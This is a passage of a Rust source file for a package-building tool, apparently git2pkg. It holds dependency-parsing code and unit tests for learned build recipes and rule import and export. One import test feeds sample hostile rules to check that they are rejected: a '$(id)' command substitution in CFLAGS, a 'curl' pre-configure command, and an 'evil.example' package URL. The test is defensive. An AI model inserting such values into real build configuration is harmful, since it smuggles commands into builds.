            if !is_generic_tool_word(name) {
                push_unique(&mut deps, MissingDep::Tool(name.to_string()));
            }
        }
        for caps in pkgdata_re.captures_iter(trimmed) {
            push_unique(&mut deps, MissingDep::PkgConfig(caps[1].to_string()));
        }
        for caps in required_library_re.captures_iter(trimmed) {
            let alternatives = &caps[1];
            // For "curses/ncurses" the more specific name is meant.
            let name = alternatives.rsplit('/').next().unwrap_or(alternatives);
            if name.is_empty() || name.len() > 64 || is_generic_tool_word(name) {
                continue;
            }
            push_unique(&mut deps, MissingDep::Library(name.to_string()));
        }
        // Autoconf projects (nano, and others) abort with a multi-line message
        // that the generic `cannot find required ... library` pattern misses.
        if lower.contains("no curses lib was found")
            || lower.contains("please install the curses header files")
        {
            push_unique(&mut deps, MissingDep::Library("ncurses".to_string()));
        }
        if !lower.contains("-- found ") {
            for caps in library_re.captures_iter(trimmed) {
                let name = caps[1].trim_start_matches("lib").trim_end_matches(".so");
                if name.is_empty() || name.len() > 64 {
                    continue;
                }
                // Pure numbers (for example `-l1`) are not library names.
                if name.chars().all(|c| c.is_ascii_digit()) {
                    continue;
                }
                push_unique(&mut deps, MissingDep::Library(name.to_string()));
            }
        }
    }

    // Finder/version errors replace the associated CMake module: no package is
    // missing; the project's finder must use config mode instead.
    let finder_issues = detect_finder_issues(output);
    if !finder_issues.is_empty() {
        deps.retain(|dep| match dep {
            MissingDep::CMakeModule(name) => !finder_issues
                .iter()
                .any(|issue| issue.module.eq_ignore_ascii_case(name)),
            _ => true,
        });
        for issue in &finder_issues {
            push_unique(&mut deps, MissingDep::FinderBroken(issue.module.clone()));
        }
    }

    // Tool messages that only repeat an already detected CMake/pkg-config
    // module (`webkit` next to `WEBKIT`) are redundant.
    let modules: Vec<String> = deps
        .iter()
        .filter_map(|dep| match dep {
            MissingDep::CMakeModule(name)
            | MissingDep::PkgConfig(name)
            | MissingDep::FinderBroken(name) => Some(name.to_ascii_lowercase()),
            _ => None,
        })
        .collect();
    deps.retain(|dep| match dep {
        MissingDep::Tool(name) => !modules.contains(&name.to_ascii_lowercase()),
        _ => true,
    });

    deps
}

fn push_unique(list: &mut Vec<MissingDep>, dep: MissingDep) {
    if !list.contains(&dep) {
        list.push(dep);
    }
}

pub fn search_command(package_manager: &str, dep: &MissingDep) -> String {
    let term = dep.search_term();
    match package_manager {
        "pacman" => format!(
            "pacman -Ssq '^{}$' || pacman -Ssq '{}' || pacman -Fx '{}Config.cmake' || pacman -Fx '{}'",
            term, term, term, term
        ),
        "apt" => format!(
            "apt-cache search '{}' || apt-file search '{}'",
            term, term
        ),
        "dnf" => format!("dnf provides '*/{}' || dnf search '{}'", term, term),
        "zypper" => format!(
            "zypper search --provides --match-exact '{}' || zypper search '{}'",
            term, term
        ),
        _ => String::new(),
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    /// The priority rule of the list, for tests that do not iterate.
    fn first_rule(store: &MappingStore, system: &str, output: &str) -> Option<HealingRule> {
        store.healing_rules_for(system, output).into_iter().next()
    }

    #[test]
    fn an_export_contains_no_repository_data() {
        let dir = std::env::temp_dir().join(format!("git2pkg-export-{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).expect("temp dir");
        let mut store = MappingStore::from_path(dir.join("learned_mappings.json"));
        store
            .learned
            .insert("arch:sample-library".to_string(), "pkg-a".to_string());
        store.learn_structure_packages("arch|cmake|deps_dir|", &["pkg-b".to_string()]);
        store.learn_healing_rule(
            "error: unusual class",
            &HealingAction::EnvAppend {
                name: "CFLAGS".to_string(),
                value: "-O2".to_string(),
            },
            &["autotools".to_string()],
        );

        let text = store.export_portable_rules().expect("export");
        assert!(text.contains(PORTABLE_SCHEMA), "{text}");
        assert!(text.contains("pkg-a"));
        assert!(!text.contains("repo:"), "{text}");
        assert!(!text.to_ascii_lowercase().contains("http"), "{text}");
        assert!(!text.contains("/home"), "{text}");
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn an_import_accepts_safe_rules_and_rejects_unsafe_ones() {
        let dir = std::env::temp_dir().join(format!("git2pkg-import-{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).expect("temp dir");
        let mut store = MappingStore::from_path(dir.join("learned_mappings.json"));

        let portable = serde_json::json!({
            "schema": PORTABLE_SCHEMA,
            "version": PORTABLE_VERSION,
            "packages": {
                "arch:sample-library": "pkg-a",
                "arch:bad-library": "http://evil.example/pkg"
            },
            "healing_rules": [
                {
                    "pattern": "error: sample class",
                    "build_systems": ["autotools"],
                    "action": {"kind": "env_append", "name": "CFLAGS", "value": "-O2"},
                    "verified": true
                },
                {
                    "pattern": "error: unsafe class",
                    "action": {"kind": "env_append", "name": "CFLAGS", "value": "$(id)"}
                },
                {
                    "pattern": "error: url class",
                    "action": {"kind": "env_append", "name": "CFLAGS", "value": "http://example.invalid"}
                },
                {
                    "pattern": "error: command class",
                    "action": {"kind": "pre_configure_cmd", "command": "curl http://example.invalid"}
                },
                {
                    "pattern": "error: safe command",
                    "action": {"kind": "pre_configure_cmd", "command": "autoreconf -fi"},
                    "verified": true
                }
            ],
            "structure": {
                "arch|cmake|deps_dir|": {
                    "packages": ["pkg-b"],
                    "flag_fixes": [
                        {"pattern": "error: sample class", "flag": "CFLAGS=-O2", "verified": true}
                    ],
                    "last_seen": 1
                }
            }
        });
        let summary = store
            .import_portable_rules(&portable.to_string())
            .expect("import");
        assert_eq!(summary.imported, 4, "{summary:?}");
        assert_eq!(summary.rejected, 4, "{summary:?}");
        assert_eq!(summary.skipped_existing, 0, "{summary:?}");
        assert!(store
            .structure_packages("arch|cmake|deps_dir|")
            .contains(&"pkg-b".to_string()));
        let rule = first_rule(&store, "autotools", "error: sample class in output")
            .expect("imported rule");
        assert!(rule.verified);

        // A second import changes nothing and reports the duplicates.
        let again = store
            .import_portable_rules(&portable.to_string())
            .expect("import");
        assert_eq!(again.imported, 0, "{again:?}");
        assert_eq!(again.skipped_existing, 4, "{again:?}");
        assert_eq!(again.rejected, 4, "{again:?}");
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn an_exported_rule_works_in_another_instance() {
        let base = std::env::temp_dir().join(format!("git2pkg-roundtrip-{}", std::process::id()));
        let _ = fs::remove_dir_all(&base);
        fs::create_dir_all(&base).expect("temp dir");
        let action = HealingAction::EnvAppend {
            name: "CXXFLAGS".to_string(),
            value: "-O1".to_string(),
        };
        let mut source = MappingStore::from_path(base.join("a.json"));
        source.learn_healing_rule("error: roundtrip class", &action, &["cmake".to_string()]);
        let text = source.export_portable_rules().expect("export");

        let mut target = MappingStore::from_path(base.join("b.json"));
        let summary = target.import_portable_rules(&text).expect("import");
        assert_eq!(summary.imported, 1, "{summary:?}");
        let rule = first_rule(
            &target,
            "cmake",
            "some output with error: roundtrip class here",
        )
        .expect("imported rule");
        assert!(rule.verified);
        assert_eq!(rule.action, action);
        let _ = fs::remove_dir_all(&base);
    }

    #[test]
    fn the_legacy_c_hypothesis_covers_modern_compiler_diagnostics() {
        let dir = std::env::temp_dir().join(format!("git2pkg-legacy-c-{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).expect("temp dir");
        let store = MappingStore::from_path(dir.join("learned_mappings.json"));

        for line in [
            "ui.c:3:1: error: too many arguments to function 'draw'",
            "ui.c:4:1: error: conflicting types for 'state'; have 'void(int)'",
            "ui.c:5:1: error: implicit declaration of function 'helper'",
            "ui.c:6:1: error: initialization of 'int *' from 'int' makes pointer from integer without a cast [-Werror=int-conversion]",
        ] {
            assert!(
                store
                    .healing_rules_for("autotools", line)
                    .iter()
                    .any(|rule| matches!(
                        &rule.action,
                        HealingAction::EnvAppend { name, .. } if name == "CFLAGS"
                    )),
                "no legacy C hypothesis for: {line}"
            );
        }

        // A linker diagnostic carries no `error:` prefix on its own line.
        assert!(store
            .healing_rules_for(
                "make",
                "/usr/bin/ld: b.o: in function 'main': b.c:(.text+0x0): multiple definition of 'value'"
            )
            .iter()
            .any(|rule| matches!(
                &rule.action,
                HealingAction::EnvAppend { name, .. } if name == "CFLAGS"
            )));

        let rule = store
            .healing_rules_for(
                "autotools",
                "ui.c:3:1: error: too many arguments to function 'draw'",
            )
            .into_iter()
            .find(|rule| {
                matches!(
                    &rule.action,
                    HealingAction::EnvAppend { name, .. } if name == "CFLAGS"
                )
            })
            .expect("legacy C rule");
        let HealingAction::EnvAppend { value, .. } = rule.action else {
            unreachable!("filtered above");
        };
        for flag in [
            "-std=gnu17",
            "-fcommon",
            "-Wno-error=implicit-function-declaration",
            "-Wno-error=incompatible-pointer-types",
            "-Wno-error=int-conversion",
        ] {
            assert!(value.contains(flag), "missing {flag} in {value}");
        }
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn rule_filters_use_the_canonical_build_system_names() {
        use crate::core::detector::BuildSystem;

        let keys: Vec<&str> = [
            BuildSystem::Cargo,
            BuildSystem::CMake,
            BuildSystem::Meson,
            BuildSystem::Qmake,
            BuildSystem::Go,
            BuildSystem::Python,
            BuildSystem::Autotools,
            BuildSystem::Make,
            BuildSystem::Unknown,
        ]
        .iter()
        .map(|system| system.key())
        .collect();
        for rule in base_healing_rules() {
            for name in &rule.build_systems {
                assert!(
                    keys.contains(&name.as_str()),
                    "unknown build system: {name}"
                );
            }
        }
        // The display label contains spaces and is never a data key.
        assert_eq!(BuildSystem::Autotools.key(), "autotools");
        assert!(BuildSystem::Autotools.label().contains(' '));
    }

    #[test]
    fn the_builtin_healing_rules_load() {
        let rules = base_healing_rules();
        assert!(rules.len() >= 5);
        for rule in rules {
            assert!(!rule.pattern.is_empty());
            assert!(Regex::new(&rule.pattern).is_ok(), "{}", rule.pattern);
            assert!(!rule.verified, "a hypothesis starts unverified");
        }
    }

    #[test]
    fn error_patterns_drop_names_and_paths() {
        let output = "ui.c:1180:6: error: conflicting types for \u{2018}ui_formula_entry_state\u{2019}; have \u{2018}void(gboolean)\u{2019}";
        let pattern = abstract_error_pattern(output).expect("pattern");
        assert!(pattern.contains("error:"), "{pattern}");
        assert!(!pattern.contains("ui_formula_entry_state"), "{pattern}");
        assert!(!pattern.contains("ui.c"), "{pattern}");
        // A number that remains in the message becomes a placeholder too.
        let numbered = abstract_error_pattern(
            "x.c:1:2: error: too many arguments to function 'f'; expected 0, have 3",
        )
        .expect("pattern");
        assert!(numbered.contains("[0-9]+"), "{numbered}");
        let re = Regex::new(&pattern).expect("regex");
        assert!(re.is_match(output));
        // Another file, line and symbol: the abstracted pattern still fits.
        assert!(re.is_match(
            "other.cc:9:3: error: conflicting types for \u{2018}other_symbol\u{2019}; have \u{2018}int(char)\u{2019}"
        ));
    }

    #[test]
    fn a_hypothesis_becomes_a_verified_rule_for_other_projects() {
        let dir = std::env::temp_dir().join(format!("git2pkg-healing-rule-{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).expect("temp dir");
        let path = dir.join("learned_mappings.json");
        let mut store = MappingStore::from_path(path.clone());

        // Project A fails with the built-in legacy C class: only a hypothesis.
        let first = "proj_a.c:12:4: error: implicit declaration of function 'helper_a'";
        let rule = first_rule(&store, "autotools", first).expect("base rule");
        assert!(!rule.verified);
        let pattern = abstract_error_pattern(first).expect("pattern");
        assert!(store.learn_healing_rule(&pattern, &rule.action, &rule.build_systems));

        // Project B with other names enters through the verified rule.
        let second = "other_b.cpp:99:1: error: implicit declaration of function 'helper_b'";
        let learned = first_rule(&store, "autotools", second).expect("learned");
        assert!(learned.verified);
        assert_eq!(learned.action, rule.action);

        // A rule for another build system is not offered.
        assert!(first_rule(&store, "cmake", "configure: error: cannot find install-sh").is_none());
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn an_older_learned_file_keeps_only_verified_knowledge() {
        let dir = std::env::temp_dir().join(format!("git2pkg-migrate-{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).expect("temp dir");
        let path = dir.join("learned_mappings.json");
        fs::write(
            &path,
            r#"{
  "schema_version": 1,
  "deps": {
    "arch|tool|cc": {"package": "pkg-a", "verified": true, "evidence": "build", "score": 5, "last_seen": 1},
    "arch|tool|ld": {"package": "pkg-b", "verified": false, "evidence": "guess", "score": 0, "last_seen": 1},
    "arch|header|noise.h": {"package": "loading", "verified": true, "evidence": "build", "score": 5, "last_seen": 1}
  },
  "build_recipes": {"sig:sample:arch": {"signature": "sample", "family": "arch", "packages": ["pkg-old"], "verified": true, "recipe_schema_version": 1}},
  "repo_profiles": {"repo:abc": ["Default"]},
  "negative_cache": ["arch|pkg-missing"],
  "healing_rules": [
    {"pattern": "error: verified class", "action": {"kind": "jobs_limit", "jobs": 1}, "verified": true},
    {"pattern": "error: guess class", "action": {"kind": "jobs_limit", "jobs": 2}, "verified": false}
  ]
}"#,
        )
        .unwrap();

        let mut store = MappingStore::from_path(path.clone());
        let note = store.take_migration_note().expect("migration note");
        assert!(
            note.contains(&format!("schema v{RECIPE_SCHEMA_VERSION}")),
            "{note}"
        );
        assert!(note.contains("kept 2 verified rules"), "{note}");
        assert_eq!(store.deps.len(), 1, "{:?}", store.deps);
        assert!(store.deps.contains_key("arch|tool|cc"));
        assert!(store.build_recipes.is_empty(), "{:?}", store.build_recipes);
        assert!(store.repo_profiles.is_empty(), "{:?}", store.repo_profiles);
        assert!(
            store.negative_cache.is_empty(),
            "{:?}",
            store.negative_cache
        );
        assert_eq!(store.healing_rules.len(), 1);
        assert!(store.healing_rules[0].verified);

        // The file is rewritten with the current schema; a second load has
        // nothing left to migrate.
        let text = fs::read_to_string(&path).unwrap();
        let value: serde_json::Value = serde_json::from_str(&text).unwrap();
        assert_eq!(value["schema_version"], RECIPE_SCHEMA_VERSION);
        let mut again = MappingStore::from_path(path);
        assert!(again.take_migration_note().is_none());
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn a_current_schema_file_keeps_its_recipes() {
        let dir = std::env::temp_dir().join(format!("git2pkg-migrate-now-{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).expect("temp dir");
        let path = dir.join("learned_mappings.json");
        fs::write(
            &path,
            format!(
                r#"{{"schema_version": {RECIPE_SCHEMA_VERSION}, "build_recipes": {{"sig:sample:arch": {{"signature": "sample", "family": "arch", "packages": ["pkg-a"], "verified": true, "recipe_schema_version": {RECIPE_SCHEMA_VERSION}}}}}}}"#
            ),
        )
        .unwrap();
        let mut store = MappingStore::from_path(path);
        assert!(store.take_migration_note().is_none());
        assert!(store.build_recipes.contains_key("sig:sample:arch"));
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn cargo_features_do_not_leak_to_another_repository() {
        let dir = std::env::temp_dir().join(format!("git2pkg-cargo-leak-{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).expect("temp dir");
        let mut store = MappingStore::from_path(dir.join("learned_mappings.json"));
        store.record_build_recipe(
            "https://example.invalid/a",
            BuildRecipe {
                signature: "arch|cargo||".to_string(),
                family: "arch".to_string(),
                tracks: "cargo".to_string(),
                cargo_features: "--features sqlite".to_string(),
                strategy: "Default".to_string(),
                ..BuildRecipe::default()
            },
        );
        let (other, exact) = store
            .apply_learned_recipe(
                "https://example.invalid/b",
                "arch|cargo||",
                "arch",
                &["cargo".to_string()],
            )
            .expect("generic recipe");
        assert!(!exact);
        assert!(other.cargo_features.is_empty(), "{other:?}");
        let (same, exact) = store
            .apply_learned_recipe("https://example.invalid/a", "arch|cargo||", "arch", &[])
            .expect("repository recipe");
        assert!(exact);
        assert_eq!(same.cargo_features, "--features sqlite");
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn a_cargo_recipe_keeps_the_recovered_features() {
        let dir = std::env::temp_dir().join(format!("git2pkg-cargo-feat-{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).expect("temp dir");
        let mut store = MappingStore::from_path(dir.join("learned_mappings.json"));
        store.record_build_recipe(
            "https://example.invalid/a",
            BuildRecipe {
                signature: "arch|cargo||".to_string(),
                family: "arch".to_string(),
                tracks: "cargo".to_string(),
                cargo_features: "--features sqlite".to_string(),
                strategy: "Default".to_string(),
                ..BuildRecipe::default()
            },
        );
        let (recipe, _) = store
            .apply_learned_recipe("https://example.invalid/a", "other-signature", "arch", &[])
            .expect("recipe");
        assert_eq!(recipe.cargo_features, "--features sqlite");
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn failed_project_finders_are_read_from_cmake_errors() {
        let output = "CMake Error at cmake/modules/FindExampleModule.cmake:42 (message):\n  Cannot find ExampleModule library 'example_cxx'\n";
        assert_eq!(
            failed_finder_modules(output),
            vec!["ExampleModule".to_string()]
        );
        let multiple = "CMake Error at /work/src/CMake/FindFoo.cmake:3 (find_package):\n  nope\nCMake Error at cmake/modules/FindBar.cmake:9 (message):\n  nope\n";
        assert_eq!(
            failed_finder_modules(multiple),
            vec!["Foo".to_string(), "Bar".to_string()]
        );
        // A standard CMake module in a search path is not a project finder.
        assert!(failed_finder_modules(
            "CMake Error at /usr/share/cmake-3.28/Modules/FindZLIB.cmake:1 (message): nope"
        )
        .is_empty());
        assert!(
            failed_finder_modules("CMake Error at CMakeLists.txt:10 (find_package): nope")
                .is_empty()
        );
    }

    #[test]
    fn imported_target_namespaces_are_read_from_generate_errors() {
        let output = "CMake Error at CMakeLists.txt:120 (target_link_libraries):\n  Target \"example-app\" links to:\n    Freetype::Freetype\n\n  but the target was not found.  Possible reasons include:\n";
        assert_eq!(
            missing_imported_namespaces(output),
            vec!["Freetype".to_string()]
        );
        // Case-insensitive, multiple namespaces, duplicates only once.
        let multiple = "target \"a\" links to: zlib::zlib but the target was not found.\nTarget \"b\" links to: ZLIB::ZLIB but the target was not found.\n";
        assert_eq!(
            missing_imported_namespaces(multiple),
            vec!["zlib".to_string(), "ZLIB".to_string()]
        );
        // Ordinary missing-library errors are not this generate-time error.
        assert!(missing_imported_namespaces(
            "error while loading shared libraries: libexample.so.1: cannot open shared object file"
        )
        .is_empty());
        assert!(
            missing_imported_namespaces("Could NOT find Example (missing: EXAMPLE_LIBRARY)")
                .is_empty()
        );
    }

    #[test]
    fn a_cargo_feature_hint_is_read_from_error_lines() {
        // `compile_error!` from build.rs or src, on the error line itself.
        let output = "error: You need to enable one DB backend. To build with previous defaults do: cargo build --features sqlite\n";
        assert_eq!(
            cargo_feature_hint(output).as_deref(),
            Some("--features sqlite")
        );
        // A list of features and the `=` form.
        assert_eq!(
            cargo_feature_hint("error: use cargo build --features=sqlite,postgres\n").as_deref(),
            Some("--features sqlite,postgres")
        );
        // An explicit all-features hint is honored.
        assert_eq!(
            cargo_feature_hint("error: run `cargo build --all-features`\n").as_deref(),
            Some("--all-features")
        );
        // No guessing without an explicit hint in an error line.
        assert_eq!(
            cargo_feature_hint("src/main.rs:3:5: error[E0425]: cannot find value `x`\n"),
            None
        );
        assert_eq!(
            cargo_feature_hint("note: you can also run cargo build --features extra\n"),
            None
        );
        assert_eq!(
            cargo_feature_hint("error: missing feature flag documentation\n"),
            None
        );
    }

    #[test]
    fn recipes_from_an_older_schema_are_refreshed() {
        let dir = std::env::temp_dir().join(format!("git2pkg-schema-{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).expect("temp dir");
        let mut store = MappingStore::from_path(dir.join("learned_mappings.json"));

        // A recipe written before the engine recorded its schema.
        let legacy = BuildRecipe {
            signature: "arch|python|web|".to_string(),
            family: "arch".to_string(),
            tracks: "python+web-frontend:pnpm".to_string(),
            strategy: "Default".to_string(),
            packages: vec!["pkg-old".to_string()],
            recipe_schema_version: 0,
            verified: true,
            ..BuildRecipe::default()
        };
        store
            .build_recipes
            .insert("sig:arch|python|web|:arch".to_string(), legacy);

        let keys = store.outdated_recipe_keys(
            "https://example.invalid/a",
            "arch|python|web|",
            "arch",
            &["python+web-frontend:pnpm".to_string(), "python".to_string()],
        );
        assert_eq!(keys, vec!["sig:arch|python|web|:arch".to_string()]);
        assert!(store
            .apply_learned_recipe(
                "https://example.invalid/a",
                "arch|python|web|",
                "arch",
                &["python".to_string()]
            )
            .is_none());

        // The next successful build writes a recipe with the current schema.
        store.record_build_recipe(
            "https://example.invalid/a",
            BuildRecipe {
                signature: "arch|python|web|".to_string(),
                family: "arch".to_string(),
                tracks: "python+web-frontend:pnpm".to_string(),
                strategy: "Default".to_string(),
                packages: vec!["pkg-new".to_string()],
                ..BuildRecipe::default()
            },
        );
        let (recipe, _) = store
            .apply_learned_recipe(
                "https://example.invalid/a",
                "arch|python|web|",
                "arch",
                &["python+web-frontend:pnpm".to_string(), "python".to_string()],
            )
            .expect("fresh recipe");
        assert_eq!(recipe.packages, vec!["pkg-new".to_string()]);
        assert_eq!(recipe.recipe_schema_version, RECIPE_SCHEMA_VERSION);
        assert!(store
            .outdated_recipe_keys(
                "https://example.invalid/a",
                "arch|python|web|",
                "arch",
                &["python".to_string()]
            )
            .is_empty());
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn a_recipe_file_without_a_schema_is_ignored() {
        let dir = std::env::temp_dir().join(format!("git2pkg-schema-file-{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).expect("temp dir");
        let path = dir.join("learned_mappings.json");
        fs::write(
            &path,
            r#"{"build_recipes":{"sig:sample:arch":{"signature":"sample","family":"arch","strategy":"Default","packages":["pkg-old"],"verified":true}}}"#,
        )
        .unwrap();

        let mut store = MappingStore::from_path(path);
        assert!(store
            .apply_learned_recipe("https://example.invalid/a", "sample", "arch", &[])
            .is_none());
        // The store migration drops recipes from a file without a schema
        // version; the one-time note reports it.
        assert!(store.build_recipes.is_empty(), "{:?}", store.build_recipes);
        assert!(store.take_migration_note().is_some());
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn recipes_carry_across_projects_by_track_key() {
        let dir = std::env::temp_dir().join(format!("git2pkg-tracks-{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).expect("temp dir");
        let mut store = MappingStore::from_path(dir.join("learned_mappings.json"));
        store.record_build_recipe(
            "https://example.invalid/a",
            BuildRecipe {
                signature: "arch|python|web|".to_string(),
                family: "arch".to_string(),
                tracks: "python+web-frontend:pnpm".to_string(),
                strategy: "Default".to_string(),
                packages: vec!["pkg-a".to_string()],
                ..BuildRecipe::default()
            },
        );

        // Another project with the same primary and side tracks reuses it.
        let (recipe, exact) = store
            .apply_learned_recipe(
                "https://example.invalid/b",
                "unrelated-signature",
                "arch",
                &["python+web-frontend:pnpm".to_string(), "python".to_string()],
            )
            .expect("combined track recipe");
        assert!(!exact, "a track hit is not a repository hit");
        assert_eq!(recipe.packages, vec!["pkg-a".to_string()]);

        // A different side track must not inherit the frontend recipe: the
        // frontend packages were never verified for a project without one.
        assert!(store
            .apply_learned_recipe(
                "https://example.invalid/c",
                "unrelated-signature",
                "arch",
                &["python+docs:sphinx".to_string(), "python".to_string()],
            )
            .is_none());

        // A recipe learned without side tracks does reach every leaner
        // composition.
        store.record_build_recipe(
            "https://example.invalid/plain",
            BuildRecipe {
                signature: "arch|python|web|".to_string(),
                family: "arch".to_string(),
                tracks: "python".to_string(),
                strategy: "Default".to_string(),
                packages: vec!["pkg-plain".to_string()],
                ..BuildRecipe::default()
            },
        );
        let (recipe, _) = store
            .apply_learned_recipe(
                "https://example.invalid/c",
                "unrelated-signature",
                "arch",
                &["python+docs:sphinx".to_string(), "python".to_string()],
            )
            .expect("lean recipe fallback");
        assert_eq!(recipe.packages, vec!["pkg-plain".to_string()]);

        // A different primary track does not match.
        assert!(store
            .apply_learned_recipe(
                "https://example.invalid/d",
                "unrelated-signature",
                "arch",
                &["cmake".to_string()]
            )
            .is_none());

        // Recipes are family-scoped: another family finds nothing.
        assert!(store
            .apply_learned_recipe(
                "https://example.invalid/e",
                "unrelated-signature",
                "debian",
                &["python+web-frontend:pnpm".to_string(), "python".to_string()]
            )
            .is_none());
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn zypper_status_and_header_lines_are_not_packages() {
        let output = "Loading repository data...\nReading installed packages...\nS | Name | Summary | Type\n---+---+---+---\n i | python3-foo | Example | package\n'loading' not in the repository\n";
        let found = packages_from_search(output, "foo", "zypper");
        assert_eq!(found, vec!["python3-foo".to_string()], "{found:?}");
        // Header and probe words never become dependency terms.
        for term in ["loading", "reading", "name"] {
            assert!(
                packages_from_search(output, term, "zypper").is_empty(),
                "{term}"
            );
        }
    }

    #[test]
    fn packages_and_flags_combine_for_the_same_structure() {
        let dir =
            std::env::temp_dir().join(format!("git2pkg-structure-combine-{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).expect("temp dir");
        let path = dir.join("learned_mappings.json");
        let mut store = MappingStore::from_path(path.clone());
        let key = "arch|cmake|deps_dir|gtk+-3.0";

        // Run A taught a package set, run B a flag that healed an error.
        store.learn_structure_packages(key, &["pkg-a".to_string()]);
        store.learn_structure_flag(key, "cmake_policy", "-DEXAMPLE=1");

        // A new project with the same structure gets both blocks.
        assert_eq!(store.structure_packages(key), vec!["pkg-a".to_string()]);
        assert_eq!(
            store.structure_flags_for_keys(key, &["cmake_policy".to_string()]),
            vec![("cmake_policy".to_string(), "-DEXAMPLE=1".to_string())]
        );
        // Another structure must not see them.
        assert!(store.structure_packages("debian|meson||").is_empty());
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn structure_packages_respect_the_track_composition() {
        let dir =
            std::env::temp_dir().join(format!("git2pkg-structure-tracks-{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).expect("temp dir");
        let mut store = MappingStore::from_path(dir.join("learned_mappings.json"));
        let key = "arch|python||";
        store.learn_structure_packages(&format!("{key}|tracks:python"), &["pkg-base".to_string()]);
        store.learn_structure_packages(
            &format!("{key}|tracks:python+web-frontend:pnpm"),
            &["pkg-node".to_string()],
        );

        let lean_keys = vec!["python".to_string()];
        assert_eq!(
            store.structure_packages_for_keys(key, &lean_keys),
            vec!["pkg-base".to_string()]
        );
        let rich_keys = vec!["python+web-frontend:pnpm".to_string(), "python".to_string()];
        assert_eq!(
            store.structure_packages_for_keys(key, &rich_keys),
            vec!["pkg-node".to_string(), "pkg-base".to_string()]
        );
        // Nothing is suggested when the block was only learned with a track
        // the current project does not have.
        assert!(store
            .structure_packages_for_keys("arch|cargo||", &lean_keys)
            .is_empty());
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn a_rich_recipe_never_reaches_a_lean_project() {
        let dir =
            std::env::temp_dir().join(format!("git2pkg-recipe-tracks-{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).expect("temp dir");
        let mut store = MappingStore::from_path(dir.join("learned_mappings.json"));
        let signature = "arch|python||";
        store.record_build_recipe(
            "https://example.invalid/lean",
            BuildRecipe {
                signature: signature.to_string(),
                family: "arch".to_string(),
                tracks: "python".to_string(),
                strategy: "Default".to_string(),
                packages: vec!["pkg-base".to_string()],
                ..BuildRecipe::default()
            },
        );
        store.record_build_recipe(
            "https://example.invalid/rich",
            BuildRecipe {
                signature: signature.to_string(),
                family: "arch".to_string(),
                tracks: "python+web-frontend:pnpm".to_string(),
                strategy: "Default".to_string(),
                packages: vec!["pkg-node".to_string()],
                ..BuildRecipe::default()
            },
        );

        // Another lean project only sees the lean recipe.
        let (lean, _) = store
            .apply_learned_recipe(
                "https://example.invalid/lean-2",
                signature,
                "arch",
                &["python".to_string()],
            )
            .expect("lean recipe");
        assert_eq!(lean.packages, vec!["pkg-base".to_string()]);

        // A richer project finds its exact recipe first; the lean recipe stays
        // untouched, so the rich run did not overwrite it.
        let (rich, _) = store
            .apply_learned_recipe(
                "https://example.invalid/rich",
                signature,
                "arch",
                &["python+web-frontend:pnpm".to_string(), "python".to_string()],
            )
            .expect("rich recipe");
        assert_eq!(rich.packages, vec!["pkg-node".to_string()]);
        assert_eq!(
            store
                .apply_learned_recipe(
                    "https://example.invalid/lean-3",
                    signature,
                    "arch",
                    &["python".to_string()],
                )
                .expect("lean recipe still there")
                .0
                .packages,
            vec!["pkg-base".to_string()]
        );
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn an_old_learning_file_still_loads() {
        let dir = std::env::temp_dir().join(format!("git2pkg-old-format-{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).expect("temp dir");
        let path = dir.join("learned_mappings.json");
        // The format before structure learning: a flat package map.
        fs::write(&path, "{\"packages\":{\"arch:sample\":\"pkg-a\"}}").expect("write");

        let store = MappingStore::from_path(path.clone());
        assert_eq!(
            store.learned.get("arch:sample").map(String::as_str),
            Some("pkg-a")
        );
        assert!(store.structure_packages("arch|cmake||").is_empty());
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn a_failed_reset_is_reported_instead_of_hidden() {
        let dir = std::env::temp_dir().join(format!("git2pkg-reset-{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).expect("temp dir");
        let path = dir.join("learned_mappings.json");

        // Nothing there: an empty result, not an error.
        assert_eq!(MappingStore::reset_at(&path), Ok(false));

        // A real file is removed.
        fs::write(&path, "{}").expect("write");
        assert_eq!(MappingStore::reset_at(&path), Ok(true));
        assert!(!path.exists());

        // Something that cannot be removed is reported as an error.
        fs::create_dir(&path).expect("dir in place");
        assert!(MappingStore::reset_at(&path).is_err());
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn a_corrupt_learning_file_is_preserved_and_not_overwritten() {
        let dir =
